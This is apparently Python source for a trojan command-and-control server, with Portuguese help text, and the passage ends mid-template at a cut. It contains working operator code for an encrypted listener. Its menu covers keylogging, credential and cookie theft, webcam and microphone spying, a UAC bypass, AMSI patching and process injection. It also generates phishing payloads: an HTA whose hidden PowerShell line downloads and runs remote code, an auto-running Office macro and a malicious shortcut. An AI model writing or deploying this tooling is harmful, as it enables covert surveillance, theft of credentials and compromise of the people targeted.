import sys 
sys .dont_write_bytecode =True 

import os 
import shlex 
import wave 
import json 
import struct 
import base64 
import socket 
import threading 
import subprocess 
import logging 
import zlib 
import hashlib 
import hmac 
from time import sleep 
from html import escape as _he 

def _check_and_install_deps ():
    deps ={
    'sounddevice':'sounddevice',
    'numpy':'numpy',
    'PIL':'Pillow',
    'cryptography':'cryptography',
    'readline':'pyreadline3',
    }
    missing =[]
    for mod ,pkg in deps .items ():
        try :
            __import__ (mod )
        except ImportError :
            missing .append (pkg )

    if missing :
        print (f"[!] Instalando dependencias: {', '.join (missing )} ...")
        for i ,pkg in enumerate (missing ):
            pct =int ((i /len (missing ))*100 )
            bar ='#'*(pct //5 )+'-'*(20 -pct //5 )
            print (f"\r  [{bar }] {pct }% - Instalando {pkg } ...",end ='',flush =True )
            subprocess .run (
            [sys .executable ,'-m','pip','install',pkg ,'-q','--disable-pip-version-check'],
            stdout =subprocess .DEVNULL ,stderr =subprocess .DEVNULL 
            )
        print (f"\r  [{'#'*20 }] 100% - Todas dependencias instaladas!     ")

_check_and_install_deps ()

import tkinter as tk 
import sounddevice as sd 
import numpy as np 

from pathlib import Path 
from datetime import datetime 
from io import BytesIO 
from PIL import Image ,ImageTk 

try :
    import readline 
    _ALL_COMMANDS =[
    '/persistence status','/persistence setup','/persistence remove',
    '/keylog start','/keylog stop','/keylog dump','/keylog status',
    '/download ','/upload ',
    '/sysinfo','/ps','/av','/creds','/cookies','/privesc',
    '/screenshot',
    '/screenstream start','/screenstream stop',
    '/mic start','/mic stop',
    '/webcam snap','/webcam stream','/webcam stop',
    '/clipboard start','/clipboard stop',
    '/uac ','/amsi',
    '/inject ','/inject_dll ',
    '/pth ','/socks start','/socks stop',
    '/local_scan ',
    '/phish hta ','/phish lnk ','/phish macro',
    '/report','/autoreport','/update',
    '/help','/clear','/exit',
    'cd ',
    ]

    def _completer (text ,state ):
        matches =[c for c in _ALL_COMMANDS if c .startswith (text )]
        return matches [state ]if state <len (matches )else None 

    readline .set_completer (_completer )
    readline .set_completer_delims ('')
    readline .parse_and_bind ('tab: complete')
except ImportError :
    pass 

HOST ="0.0.0.0"
PORT =443 

AUTH_SECRET =b"ALTERE-ANTES-DO-DEPLOY-segredo-compartilhado"

_audit_log =logging .getLogger ("c2_audit")
_audit_log .setLevel (logging .INFO )
KEYLOGGER_PATH ="keylog_dumps"
DOWNLOAD_PATH ="downloads"
SCREENSHOT_PATH ="screenshots"
WEBCAM_PATH ="webcam_captures"
AUDIO_PATH ="audio_captures"
REPORTS_PATH ="reports"
PHISHING_PATH ="phishing_payloads"

session_data ={}

class AESSocket :
    """Wrapper que encripta/decripta toda comunicacao via AES-256-GCM"""

    def __init__ (self ,sock ,key =None ):
        self .sock =sock 
        self .key =key 

    def handshake_server (self ):
        from cryptography .hazmat .primitives .asymmetric import ec 
        from cryptography .hazmat .primitives import serialization ,hashes 
        from cryptography .hazmat .primitives .kdf .hkdf import HKDF 

        cli_len =struct .unpack ('>H',self ._raw_recv (2 ))[0 ]
        cli_pub_bytes =self ._raw_recv (cli_len )
        client_pub =serialization .load_der_public_key (cli_pub_bytes )

        private_key =ec .generate_private_key (ec .SECP384R1 ())
        public_bytes =private_key .public_key ().public_bytes (
        serialization .Encoding .DER ,
        serialization .PublicFormat .SubjectPublicKeyInfo 
        )
        self .sock .send (struct .pack ('>H',len (public_bytes ))+public_bytes )

        shared =private_key .exchange (ec .ECDH (),client_pub )
        self ._shared =shared 
        self .key =HKDF (
        algorithm =hashes .SHA256 (),length =32 ,salt =None ,info =b'c2-aes-key'
        ).derive (shared )

    def _raw_recv (self ,n ):
        data =b''
        while len (data )<n :
            chunk =self .sock .recv (n -len (data ))
            if not chunk :
                raise ConnectionError ("Conexao fechada")
            data +=chunk 
        return data 

    def send (self ,data ):
        if isinstance (data ,str ):
            data =data .encode ()
        if self .key :
            from cryptography .hazmat .primitives .ciphers .aead import AESGCM 
            nonce =os .urandom (12 )
            cipher =AESGCM (self .key )
            ct =cipher .encrypt (nonce ,data ,None )
            packet =nonce +ct 
            self .sock .send (struct .pack ('>I',len (packet ))+packet )
        else :
            self .sock .send (data )

    def recv (self ,bufsize =65536 ):
        if self .key :
            from cryptography .hazmat .primitives .ciphers .aead import AESGCM 
            header =self ._raw_recv (4 )
            pkt_len =struct .unpack ('>I',header )[0 ]
            packet =self ._raw_recv (pkt_len )
            nonce =packet [:12 ]
            ct =packet [12 :]
            cipher =AESGCM (self .key )
            return cipher .decrypt (nonce ,ct ,None )
        else :
            return self .sock .recv (bufsize )

    def settimeout (self ,t ):
        self .sock .settimeout (t )

    def close (self ):
        self .sock .close ()

    def fileno (self ):
        return self .sock .fileno ()

clients =[]
clients_lock =threading .Lock ()

def _heartbeat (client_info ,interval =60 ):
    conn =client_info ['conn']
    try :
        conn .sock .setsockopt (socket .SOL_SOCKET ,socket .SO_KEEPALIVE ,1 )
    except Exception :
        pass 
    while client_info ['alive']:
        sleep (interval )
        if not client_info ['alive']or client_info .get ('active',False ):
            continue 
        try :
            import select as _sel 
            r ,_ ,e =_sel .select ([conn .fileno ()],[],[conn .fileno ()],0 )
            if e :
                raise ConnectionError ("socket error")
            if r :
                raw =conn .sock .recv (1 ,socket .MSG_PEEK )
                if not raw :
                    raise ConnectionError ("EOF")
        except Exception :
            client_info ['alive']=False 

def accept_connections (server_socket ):
    while True :
        try :
            conn ,addr =server_socket .accept ()

            aes_conn =AESSocket (conn )
            try :
                aes_conn .handshake_server ()
            except Exception :
                conn .close ()
                continue 

            try :
                srv_token =hmac .new (AUTH_SECRET ,aes_conn ._shared +b"server","sha256").digest ()
                aes_conn .send (srv_token )
                aes_conn .settimeout (10 )
                cli_token =aes_conn .recv (1024 )
                cli_expected =hmac .new (AUTH_SECRET ,aes_conn ._shared +b"client","sha256").digest ()
                if not hmac .compare_digest (cli_token ,cli_expected ):
                    conn .close ()
                    continue 
                aes_conn .settimeout (None )
            except Exception :
                conn .close ()
                continue 

            hostname ="Desconhecido"
            os_type ="?"
            username ="?"

            aes_conn .settimeout (5 )
            try :
                hello =aes_conn .recv (1024 ).decode ('utf-8',errors ='ignore')
            except Exception :
                hello =""

            if "[HELLO]"in hello and "[/HELLO]"in hello :
                payload =hello .split ("[HELLO]")[1 ].split ("[/HELLO]")[0 ]
                parts =payload .split ("|")
                hostname =parts [0 ]if len (parts )>0 else "Desconhecido"
                os_type =parts [1 ]if len (parts )>1 else "?"
                username =parts [2 ]if len (parts )>2 else "?"

            client_info ={
            'conn':aes_conn ,
            'addr':addr ,
            'hostname':hostname ,
            'username':username ,
            'os':os_type ,
            'time':datetime .now ().strftime ('%H:%M:%S'),
            'alive':True ,
            'active':False ,
            'encrypted':True ,
            'session_id':id (aes_conn )
            }

            with clients_lock :
                clients .append (client_info )

            threading .Thread (target =_heartbeat ,args =(client_info ,),daemon =True ).start ()

            print (f"\n\n[+] Nova conexao: {username }@{hostname } ({addr [0 ]}) [{os_type }] [AES-256]")
            print ("[!] Digite 'refresh' ou pressione Enter para atualizar a lista\n")

        except OSError :
            break 
        except Exception as e :
            print (f"\n[-] Erro ao aceitar conexao: {e }")

def print_banner ():
    print ("""
╔══════════════════════════════════════════════════════════════════════╗
║                  TROJAN COMMAND & CONTROL CENTER                     ║
║                               by KLSA                                ║
╚══════════════════════════════════════════════════════════════════════╝
""")

def print_help (start_page =None ):
    pages =[

    """
╔═══════════════════════════════════════════════════════════════════════════╗
║                    COMANDOS DA APLICACAO  [Pagina 1/4]                    ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  PERSISTENCE:                                                             ║
║    /persistence status            - Checa o status de persistencia        ║
║    /persistence setup             - Instala persistencia                  ║
║    /persistence remove            - Remove toda a persistencia            ║
║                                                                           ║
║  KEYLOGGER:                                                               ║
║    /keylog status                 - Checa o status do keylog              ║
║    /keylog start                  - Inicia o keylogger                    ║
║    /keylog stop                   - Para o keylogger                      ║
║    /keylog dump                   - Mostra as teclas capturadas           ║
║                                                                           ║
║  FILE TRANSFER:                                                           ║
║    /download "<remote_path>"      - Download do arquivo                   ║
║    /upload "<local_file>"         - Upload do arquivo                     ║
║            "<remote_path>"                                                ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝""",

    """
╔═══════════════════════════════════════════════════════════════════════════╗
║                    COMANDOS DA APLICACAO  [Pagina 2/4]                    ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  RECON:                                                                   ║
║    /sysinfo                       - Enumeracao completa do sistema        ║
║    /ps                            - Lista todos os processos              ║
║    /av                            - Detecta AV/EDR instalados             ║
║    /creds                         - Coleta TODAS as credenciais           ║
║                                     (WiFi, Browsers, CredManager, SAM)    ║
║    /cookies                       - Extrai cookies dos browsers           ║
║    /privesc                       - Checa vetores de escalacao            ║
║    /screenshot                    - Captura screenshot                    ║
║    /screenstream start [seg]      - Stream da tela em tempo real          ║
║    /screenstream stop             - Para o stream da tela                 ║
║                                                                           ║
║  AUDIO / VIDEO:                                                           ║
║    /mic start                     - Escuta microfone em tempo real        ║
║    /mic stop                      - Para a escuta do microfone            ║
║    /webcam snap                   - Captura foto da webcam                ║
║    /webcam stream                 - Stream da webcam em tempo real        ║
║    /webcam stop                   - Para o stream da webcam               ║
║    /clipboard start               - Monitora clipboard em tempo real      ║
║    /clipboard stop                - Para o monitor de clipboard           ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝""",

    """
╔═══════════════════════════════════════════════════════════════════════════╗
║                    COMANDOS DA APLICACAO  [Pagina 3/4]                    ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  EXPLOITATION:                                                            ║
║    /uac <command>                 - UAC Bypass via fodhelper              ║
║    /amsi                          - Patcha AMSI + ETW (evasao)            ║
║    /inject <pid> <shellcode_b64>  - Injeta shellcode em processo          ║
║    /inject_dll <pid> <dll_path>   - Injeta DLL em processo                ║
║                                                                           ║
║  LATERAL MOVEMENT:                                                        ║
║    /pth <ip> <user> <hash> [cmd]  - Pass-the-Hash + exec remoto           ║
║    /socks start [port]            - Inicia SOCKS5 proxy reverso           ║
║    /socks stop                    - Para o SOCKS5 proxy                   ║
║    /local_scan <ex:192.168.1>     - Scaneia a rede local                  ║
║                                                                           ║
║  PHISHING (local - executado no servidor):                                ║
║    /phish hta <url>               - Gera payload HTA                      ║
║    /phish lnk <target> <name>     - Gera atalho LNK malicioso             ║
║    /phish macro                   - Gera macro VBA para Office            ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝""",

    """
╔═══════════════════════════════════════════════════════════════════════════╗
║                    COMANDOS DA APLICACAO  [Pagina 4/4]                    ║
╠═══════════════════════════════════════════════════════════════════════════╣
║                                                                           ║
║  REPORT:                                                                  ║
║    /report                        - Gera relatorio HTML da sessao         ║
║    /autoreport                    - Coleta TUDO + gera report completo    ║
║                                     (roda todos os comandos sozinho)      ║
║                                                                           ║
║  SYSTEM:                                                                  ║
║    cd <path>                      - Muda o diretorio                      ║
║    /exit                          - Volta para o menu de sessoes          ║
║    /help                          - Mostra o help menu                    ║
║    /clear                         - Limpa a tela                          ║
║                                                                           ║
║  SHELL COMMANDS:                                                          ║
║    Qualquer outro comando sera executado como um comando de shell         ║
║                                                                           ║
╠═══════════════════════════════════════════════════════════════════════════╣
║  DICAS:                                                                   ║
║    - Use /help <pagina> para ir direto (ex: /help 3)                      ║
║    - /creds coleta WiFi + Browser + CredManager + SAM de uma vez          ║
║    - /report coleta tudo automaticamente e gera HTML                      ║
║    - /amsi deve ser executado ANTES de rodar scripts PowerShell           ║
║                                                                           ║
╚═══════════════════════════════════════════════════════════════════════════╝""",
    ]

    current =0 
    if start_page is not None and 1 <=start_page <=len (pages ):
        current =start_page -1 
    while True :
        print (pages [current ])
        if len (pages )==1 :
            break 
        nav =f"\n  Pagina {current +1 }/{len (pages )}  |  "
        if current >0 :
            nav +="[P] Anterior  "
        if current <len (pages )-1 :
            nav +="[N] Proxima  "
        nav +="[A] Ver todas  [Q] Sair"
        print (nav )

        try :
            choice =input ("  > ").strip ().lower ()
        except (EOFError ,KeyboardInterrupt ):
            break 

        if choice in ('n','next','')and current <len (pages )-1 :
            current +=1 
        elif choice in ('p','prev','b')and current >0 :
            current -=1 
        elif choice =='a':
            for pg in pages :
                print (pg )
            break 
        elif choice in ('q','quit','exit','sair'):
            break 
        elif choice .isdigit ():
            idx =int (choice )-1 
            if 0 <=idx <len (pages ):
                current =idx 
            else :
                print (f"  [!] Pagina invalida. Use 1-{len (pages )}")
        else :
            break 

def print_sessions ():
    with clients_lock :
        alive =[c for c in clients if c ['alive']]

    if not alive :
        print ("\n[!] Nenhum cliente conectado. Aguardando conexoes ...\n")
        return 

    print (f"\n{'='*95 }")
    print (f"  {'#':<5} {'USUARIO':<15} {'HOSTNAME':<18} {'IP':<18} {'OS':<10} {'CRYPTO':<10} {'HORA'}")
    print (f"{'='*95 }")

    for i ,c in enumerate (alive ):
        enc ="AES-256"if c .get ('encrypted')else "PLAIN"
        print (f"  {i +1 :<5} {c ['username']:<15} {c ['hostname']:<18} {c ['addr'][0 ]:<18} {c ['os']:<10} {enc :<10} {c ['time']}")

    print (f"{'='*95 }")
    print (f"  Total: {len (alive )} cliente(s)\n")

def _print_progress_bar (current ,total ,prefix ='',suffix ='',length =40 ,show_bytes =True ):
    """Desenha barra de progresso em tempo real"""
    if total <=0 :
        return 
    pct =min (current /total ,1.0 )
    filled =int (length *pct )
    bar ='\033[1;32m'+'#'*filled +'\033[0;90m'+'-'*(length -filled )+'\033[0m'

    if show_bytes :
        if total >=1024 *1024 :
            size_str =f" ({current /(1024 *1024 ):.1f}MB/{total /(1024 *1024 ):.1f}MB)"
        elif total >=1024 :
            size_str =f" ({current /1024 :.1f}KB/{total /1024 :.1f}KB)"
        else :
            size_str =f" ({current }B/{total }B)"
    else :
        size_str =""

    line =f"  {prefix } [{bar }] {pct *100 :.0f}%{size_str } {suffix }"

    print (f"\r\033[K{line }",end ='',flush =True )

def save_downloaded_file (data ,original_filename ,sha256_expected =None ):
    try :
        if not os .path .exists (DOWNLOAD_PATH ):
            os .makedirs (DOWNLOAD_PATH )

        compressed =base64 .b64decode (data .strip ())
        try :
            file_data =zlib .decompress (compressed )
        except zlib .error :
            file_data =compressed 

        if sha256_expected :
            actual =hashlib .sha256 (file_data ).hexdigest ()
            if actual !=sha256_expected :
                print (f"\n[!] AVISO: Hash mismatch — arquivo pode estar corrompido!")
            else :
                print (f"\n[+] Integridade verificada (SHA256: {actual [:16 ]}...)")

        timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
        name ,ext =os .path .splitext (original_filename )
        filename =f"{name }_{timestamp }{ext }"

        filepath =os .path .join (DOWNLOAD_PATH ,filename )

        with open (filepath ,"wb")as f :
            f .write (file_data )

        print (f"\n[+] File downloaded: {filepath }")
        return True 

    except Exception as e :
        print (f"\n[-] Erro ao salvar o arquivo: {e }")
        return False 

def read_file_to_upload (filepath ):
    try :
        if not os .path .exists (filepath ):
            print (f"[-] Arquivo não encontrado: {filepath }")
            return None 

        with open (filepath ,"rb")as f :
            file_data =f .read ()

        sha256 =hashlib .sha256 (file_data ).hexdigest ()
        compressed =zlib .compress (file_data ,level =6 )

        return {
        'data':base64 .b64encode (compressed ).decode ('utf-8'),
        'sha256':sha256 ,
        'size':len (file_data ),
        'compressed_size':len (compressed ),
        'filename':Path (filepath ).name 
        }

    except Exception as e :
        print (f"[-] Erro na leitura do arquivo: {e }")
        return None 

def clean_screen ():
    os .system ('cls'if os .name =='nt'else 'clear')

def save_keylog (data ,filename =None ):
    try :
        if not os .path .exists (KEYLOGGER_PATH ):
            os .makedirs (KEYLOGGER_PATH )

        if not filename :
            timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
            filename =f"keylog_{timestamp }.txt"

        file_path =os .path .join (KEYLOGGER_PATH ,filename )

        with open (file_path ,'w',encoding ='utf-8')as f :
            f .write (data )

        print (f"\n[+] O Keylog foi salvo com sucesso em: {filename }")
        return True 

    except Exception as e :
        print (f"\n[-] Erro ao salvar as teclas")
        return False 

class ScreenStreamViewer :
    def __init__ (self ):
        self .running =False
        self ._fq =None
        self ._thread =None
        self ._ready =threading .Event ()

    def start (self ):
        import queue
        self ._fq =queue .Queue (maxsize =3 )
        self ._thread =threading .Thread (target =self ._tk_loop ,daemon =True )
        self ._thread .start ()
        self ._ready .wait (timeout =5 )

    def _tk_loop (self ):
        root =tk .Tk ()
        root .title ("Screen Stream 30fps | Feche para parar")
        root .configure (bg ='black')
        label =tk .Label (root ,bg ='black')
        label .pack (fill =tk .BOTH ,expand =True )
        root .geometry ("960x540")
        _img_ref =[None ]

        def poll ():
            try :
                jpg =self ._fq .get_nowait ()
                img =Image .open (BytesIO (jpg ))
                w ,h =root .winfo_width (),root .winfo_height ()
                if w >1 and h >1 :
                    img .thumbnail ((w ,h ),Image .NEAREST )
                _img_ref [0 ]=ImageTk .PhotoImage (img )
                label .configure (image =_img_ref [0 ])
            except Exception :
                pass
            if self .running :
                root .after (16 ,poll )
            else :
                root .destroy ()

        def on_close ():
            self .running =False

        root .protocol ("WM_DELETE_WINDOW",on_close )
        self .running =True
        self ._ready .set ()
        root .after (16 ,poll )
        root .mainloop ()
        self .running =False

    def update_frame (self ,jpg_bytes ):
        if not self ._fq :
            return
        try :
            self ._fq .put_nowait (jpg_bytes )
        except Exception :
            try :
                self ._fq .get_nowait ()
                self ._fq .put_nowait (jpg_bytes )
            except Exception :
                pass

    def tick (self ):
        pass

    def stop (self ):
        self .running =False

def generate_hta_payload (url ):
    if not os .path .exists (PHISHING_PATH ):
        os .makedirs (PHISHING_PATH )

    hta_code =(
    '<html>\n<head>\n<script language="VBScript">\n'
    'Sub RunPS()\n'
    '    Set objShell = CreateObject("WScript.Shell")\n'
    '    objShell.Run "powershell -ep bypass -w hidden -c ""'
    "IEX(New-Object Net.WebClient).DownloadString('"+url +"')\"\""+', 0, False\n'
    '    window.close\n'
    'End Sub\n'
    'RunPS\n'
    '</script>\n</head>\n<body>\n'
    '<h1>Carregando documento...</h1>\n'
    '</body>\n</html>'
    )

    timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
    filepath =os .path .join (PHISHING_PATH ,f"payload_{timestamp }.hta")
    with open (filepath ,'w')as f :
        f .write (hta_code )

    print (f"[+] HTA payload gerado: {filepath }")
    print (f"[!] URL de callback: {url }")
    print (f"[!] Distribua via link ou email")
    return filepath 

def generate_lnk_payload (target_cmd ,lnk_name ):
    if not os .path .exists (PHISHING_PATH ):
        os .makedirs (PHISHING_PATH )

    lnk_full =os .path .join (PHISHING_PATH ,lnk_name )
    ps_script =(
    '$WshShell = New-Object -ComObject WScript.Shell\n'
    '$Shortcut = $WshShell.CreateShortcut("'+lnk_full +'.lnk")\n'
    '$Shortcut.TargetPath = "C:\\Windows\\System32\\cmd.exe"\n'
    '$Shortcut.Arguments = "/c '+target_cmd +'"\n'
    '$Shortcut.IconLocation = "C:\\Windows\\System32\\shell32.dll,1"\n'
    '$Shortcut.WindowStyle = 7\n'
    '$Shortcut.Save()'
    )

    timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
    ps_path =os .path .join (PHISHING_PATH ,f"gen_lnk_{timestamp }.ps1")
    with open (ps_path ,'w')as f :
        f .write (ps_script )

    print (f"[+] Script de geracao LNK salvo: {ps_path }")
    print (f"[!] Execute no Windows: powershell -ep bypass {ps_path }")
    print (f"[!] O atalho '{lnk_name }.lnk' sera criado em {PHISHING_PATH }/")
    return ps_path 

def generate_macro_payload ():
    if not os .path .exists (PHISHING_PATH ):
        os .makedirs (PHISHING_PATH )

    macro =(
    'Sub AutoOpen()\n'
    '    Dim objShell As Object\n'
    '    Set objShell = CreateObject("WScript.Shell")\n'
    '    objShell.Run "powershell -ep bypass -w hidden -e " & payload(), 0, False\n'
    'End Sub\n'
    '\n'
    'Sub Document_Open()\n'
    '    AutoOpen\n'
    'End Sub\n'
    '\n'
    'Function payload() As String\n'
    "    ' Coloque aqui o payload em base64\n"
    "    ' Gere com: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(IEX(cmd)))\n"
    '    payload = "PAYLOAD_BASE64_AQUI"\n'
    'End Function'
    )

    timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
    filepath =os .path .join (PHISHING_PATH ,f"macro_{timestamp }.vba")
    with open (filepath ,'w')as f :
        f .write (macro )

    print (f"[+] Macro VBA gerada: {filepath }")
    print (f"[!] Cole no Editor VBA do Word/Excel (Alt+F11)")
    print (f"[!] Salve como .docm ou .xlsm")
    return filepath 

def generate_report (client_info ,collected_data ):
    if not os .path .exists (REPORTS_PATH ):
        os .makedirs (REPORTS_PATH )

    timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
    hostname =client_info .get ('hostname','unknown')
    report_path =os .path .join (REPORTS_PATH ,f"report_{hostname }_{timestamp }.html")

    sections_html =""
    for title ,content in collected_data .items ():
        escaped =content .replace ('&','&amp;').replace ('<','&lt;').replace ('>','&gt;')
        sections_html +=(
        '        <div class="section">\n'
        '            <h2>'+title +'</h2>\n'
        '            <pre>'+escaped +'</pre>\n'
        '        </div>\n'
        )

    crypto_val ='AES-256-GCM'if client_info .get ('encrypted')else 'Plaintext'
    ip_val =_he (client_info .get ('addr',['?'])[0 ])
    user_val =_he (client_info .get ('username','?'))
    os_val =_he (client_info .get ('os','?'))
    hostname =_he (hostname )
    date_val =datetime .now ().strftime ('%d/%m/%Y %H:%M')

    _REPORT_TEMPLATE =(
    '<!DOCTYPE html>\n<html>\n<head>\n'
    '    <meta charset="UTF-8">\n'
    '    <title>Red Team Report - {{HOSTNAME}}</title>\n'
    '    <style>\n'
    '        body { font-family: Segoe UI, Tahoma, sans-serif; background: rgb(26,26,46); color: #eee; padding: 40px; }\n'
    '        .header { background: linear-gradient(135deg, rgb(233,69,96), rgb(15,52,96)); padding: 30px; border-radius: 10px; margin-bottom: 30px; }\n'
    '        .header h1 { margin: 0; font-size: 28px; }\n'
    '        .header p { margin: 5px 0 0; opacity: 0.8; }\n'
    '        .info-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin-bottom: 30px; }\n'
    '        .info-card { background: rgb(22,33,62); padding: 15px; border-radius: 8px; border-left: 4px solid rgb(233,69,96); }\n'
    '        .info-card label { font-size: 12px; color: rgb(136,136,136); text-transform: uppercase; }\n'
    '        .info-card value { font-size: 18px; display: block; margin-top: 5px; }\n'
    '        .section { background: rgb(22,33,62); padding: 20px; border-radius: 8px; margin-bottom: 20px; }\n'
    '        .section h2 { color: rgb(233,69,96); margin-top: 0; border-bottom: 1px solid rgb(51,51,51); padding-bottom: 10px; }\n'
    '        pre { background: rgb(15,15,35); padding: 15px; border-radius: 5px; overflow-x: auto; font-size: 13px; line-height: 1.5; white-space: pre-wrap; }\n'
    '        .footer { text-align: center; padding: 20px; color: rgb(102,102,102); font-size: 12px; }\n'
    '    </style>\n</head>\n<body>\n'
    '    <div class="header">\n'
    '        <h1>RED TEAM ASSESSMENT REPORT</h1>\n'
    '        <p>Gerado automaticamente pelo C2 Framework</p>\n'
    '    </div>\n'
    '    <div class="info-grid">\n'
    '        <div class="info-card"><label>Alvo</label><value>{{HOSTNAME}}</value></div>\n'
    '        <div class="info-card"><label>IP</label><value>{{IP}}</value></div>\n'
    '        <div class="info-card"><label>Usuario</label><value>{{USER}}</value></div>\n'
    '        <div class="info-card"><label>SO</label><value>{{OS}}</value></div>\n'
    '        <div class="info-card"><label>Data</label><value>{{DATE}}</value></div>\n'
    '        <div class="info-card"><label>Criptografia</label><value>{{CRYPTO}}</value></div>\n'
    '    </div>\n'
    '    {{SECTIONS}}\n'
    '    <div class="footer"><p>Trojan C2 Framework by KLSA | Relatorio confidencial</p></div>\n'
    '</body>\n</html>'
    )

    html =(_REPORT_TEMPLATE 
    .replace ('{{HOSTNAME}}',hostname )
    .replace ('{{IP}}',ip_val )
    .replace ('{{USER}}',user_val )
    .replace ('{{OS}}',os_val )
    .replace ('{{DATE}}',date_val )
    .replace ('{{CRYPTO}}',crypto_val )
    .replace ('{{SECTIONS}}',sections_html )
    )

    with open (report_path ,'w',encoding ='utf-8')as f :
        f .write (html )

    return report_path 

def generate_autoreport (client_info ,collected_data ,summary_text ):
    if not os .path .exists (REPORTS_PATH ):
        os .makedirs (REPORTS_PATH )

    timestamp =datetime .now ().strftime ("%Y%m%d_%H%M%S")
    hostname =client_info .get ('hostname','unknown')
    report_path =os .path .join (REPORTS_PATH ,f"autoreport_{hostname }_{timestamp }.html")

    crypto_val ='AES-256-GCM'if client_info .get ('encrypted')else 'Plaintext'
    ip_val =_he (client_info .get ('addr',['?'])[0 ])
    user_val =_he (client_info .get ('username','?'))
    os_val =_he (client_info .get ('os','?'))
    hostname =_he (hostname )
    date_val =datetime .now ().strftime ('%d/%m/%Y %H:%M:%S')

    total_findings =0 
    critical =0 
    for content in collected_data .values ():
        if not content .startswith ('_IMG_'):
            total_findings +=content .count ('[!]')
            critical +=content .count ('[!!!]')

    sections_html =''
    section_nav =''
    colors =[
    'rgb(233,69,96)','rgb(0,188,212)','rgb(76,175,80)',
    'rgb(255,152,0)','rgb(156,39,176)','rgb(33,150,243)'
    ]
    for i ,(title ,content )in enumerate (collected_data .items ()):
        color =colors [i %len (colors )]
        section_id ='sec_'+str (i )
        is_img =content .startswith ('_IMG_')
        finding_count =0 if is_img else (content .count ('[!]')+content .count ('[!!!]'))

        section_nav +=(
        '        <a href="'+'#'+section_id +'" class="nav-item" '
        'style="border-left-color: '+color +'">'
        +title +' <span class="badge">'+str (finding_count )+'</span></a>\n'
        )

        if is_img :
            rest =content [5 :]
            mime ,b64data =rest .split (':',1 )if ':'in rest else ('image/jpeg',rest )
            sections_html +=(
            '    <div class="section" id="'+section_id +'">\n'
            '        <h2 style="color: '+color +'">'+title +'</h2>\n'
            '        <img src="data:'+mime +';base64,'+b64data .strip ()+'" '
            'style="max-width:100%;border-radius:8px;margin-top:10px;" />\n'
            '    </div>\n'
            )
        else :
            escaped =content .replace ('&','&amp;').replace ('<','&lt;').replace ('>','&gt;')
            sections_html +=(
            '    <div class="section" id="'+section_id +'">\n'
            '        <h2 style="color: '+color +'">'+title +'</h2>\n'
            '        <pre>'+escaped +'</pre>\n'
            '    </div>\n'
            )

    summary_escaped =summary_text .replace ('&','&amp;').replace ('<','&lt;').replace ('>','&gt;')

    total_sections =str (len (collected_data ))
    findings_str =str (total_findings )
    critical_str =str (critical )

    _TPL =(
    '<!DOCTYPE html>\n<html lang="pt-BR">\n<head>\n'
    '    <meta charset="UTF-8">\n'
    '    <title>Auto Report - '+hostname +'</title>\n'
    '    <style>\n'
    '        * { margin: 0; padding: 0; box-sizing: border-box; }\n'
    '        body { font-family: Segoe UI, Tahoma, sans-serif; background: rgb(13,17,23); color: rgb(230,237,243); }\n'
    '        .top-bar { background: linear-gradient(90deg, rgb(233,69,96), rgb(15,52,96), rgb(0,188,212)); height: 4px; }\n'
    '        .container { max-width: 1200px; margin: 0 auto; padding: 30px 20px; }\n'
    '        .header { background: rgb(22,27,34); border: 1px solid rgb(48,54,61); border-radius: 12px; padding: 30px; margin-bottom: 25px; }\n'
    '        .header h1 { font-size: 26px; margin-bottom: 5px; }\n'
    '        .header h1 span { color: rgb(233,69,96); }\n'
    '        .header p { color: rgb(125,133,144); font-size: 14px; }\n'
    '        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(160px, 1fr)); gap: 15px; margin-bottom: 25px; }\n'
    '        .stat-card { background: rgb(22,27,34); border: 1px solid rgb(48,54,61); border-radius: 10px; padding: 20px; text-align: center; }\n'
    '        .stat-card .number { font-size: 32px; font-weight: bold; }\n'
    '        .stat-card .label { font-size: 12px; color: rgb(125,133,144); text-transform: uppercase; margin-top: 5px; }\n'
    '        .stat-card.red .number { color: rgb(233,69,96); }\n'
    '        .stat-card.blue .number { color: rgb(0,188,212); }\n'
    '        .stat-card.green .number { color: rgb(76,175,80); }\n'
    '        .stat-card.orange .number { color: rgb(255,152,0); }\n'
    '        .stat-card.purple .number { color: rgb(156,39,176); }\n'
    '        .layout { display: grid; grid-template-columns: 250px 1fr; gap: 20px; }\n'
    '        .sidebar { position: sticky; top: 20px; align-self: start; }\n'
    '        .nav-item { display: block; background: rgb(22,27,34); border: 1px solid rgb(48,54,61); border-left: 3px solid rgb(233,69,96); '
    'border-radius: 6px; padding: 12px 15px; margin-bottom: 8px; color: rgb(230,237,243); text-decoration: none; font-size: 13px; transition: background 0.2s; }\n'
    '        .nav-item:hover { background: rgb(30,37,46); }\n'
    '        .badge { background: rgb(233,69,96); color: white; border-radius: 10px; padding: 2px 8px; font-size: 11px; margin-left: 8px; }\n'
    '        .main { min-width: 0; }\n'
    '        .summary { background: rgb(22,27,34); border: 1px solid rgb(48,54,61); border-radius: 10px; padding: 20px; margin-bottom: 25px; }\n'
    '        .summary h2 { color: rgb(255,152,0); margin-bottom: 15px; font-size: 18px; }\n'
    '        .summary pre { background: rgb(13,17,23); border: 1px solid rgb(48,54,61); border-radius: 6px; padding: 15px; font-size: 13px; line-height: 1.8; white-space: pre-wrap; }\n'
    '        .section { background: rgb(22,27,34); border: 1px solid rgb(48,54,61); border-radius: 10px; padding: 20px; margin-bottom: 20px; }\n'
    '        .section h2 { margin-bottom: 15px; font-size: 18px; border-bottom: 1px solid rgb(48,54,61); padding-bottom: 10px; }\n'
    '        .section pre { background: rgb(13,17,23); border: 1px solid rgb(48,54,61); border-radius: 6px; padding: 15px; font-size: 12px; line-height: 1.6; overflow-x: auto; white-space: pre-wrap; }\n'
